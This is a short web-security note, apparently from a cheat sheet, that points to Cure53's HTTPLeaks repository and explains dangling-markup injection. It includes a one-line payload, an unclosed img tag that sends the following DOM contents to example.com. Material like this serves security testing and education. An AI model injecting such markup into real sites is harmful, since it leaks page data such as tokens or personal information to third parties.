## Cure53's HTTPLeaks repository

This repository is a gold mine for finding ways to leak data via HTTP requests and HTML: https://github.com/cure53/HTTPLeaks.

## Dangling markup

You can leak the contents of the DOM to a third-party via dangling markup. In order for this to work, there mist be a quote lying around in the DOM that eventually closes the `src` attribute.

```html
<img src='http://example.com/?
```